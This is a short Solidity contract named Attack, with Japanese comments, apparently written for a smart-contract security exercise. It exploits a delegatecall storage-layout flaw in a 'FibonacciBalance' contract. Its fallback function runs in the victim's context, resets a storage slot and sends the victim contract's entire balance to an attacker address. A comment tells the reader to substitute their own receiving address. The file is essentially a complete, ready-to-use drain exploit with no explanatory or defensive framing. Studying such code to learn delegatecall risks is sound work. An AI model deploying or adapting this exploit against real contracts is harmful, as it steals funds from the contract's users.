// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

contract Attack {
    // FibonacciBalance と同じスロット配置に合わせる（delegatecall前提）
    address public fibonacciLibrary;      // slot 0（被害側の slot0）
    uint256 public calculatedFibNumber;   // slot 1（被害側の slot1）

    // 攻撃先（あなたの受取アドレス）に置き換えてください
    address payable constant ATTACKER = payable(0x1234567890123456789012345678901234567890);

    // 指定関数が無い時に呼ばれる（被害側から delegatecall で実行される想定）
    fallback() external payable {
        // 被害側の slot1（calculatedFibNumber）を書き換え
        calculatedFibNumber = 0;

        // delegatecall 文脈なので、ここでの送金元は「被害コントラクト」
        (bool ok, ) = ATTACKER.call{value: address(this).balance}("");
        require(ok, "drain failed");
    }
}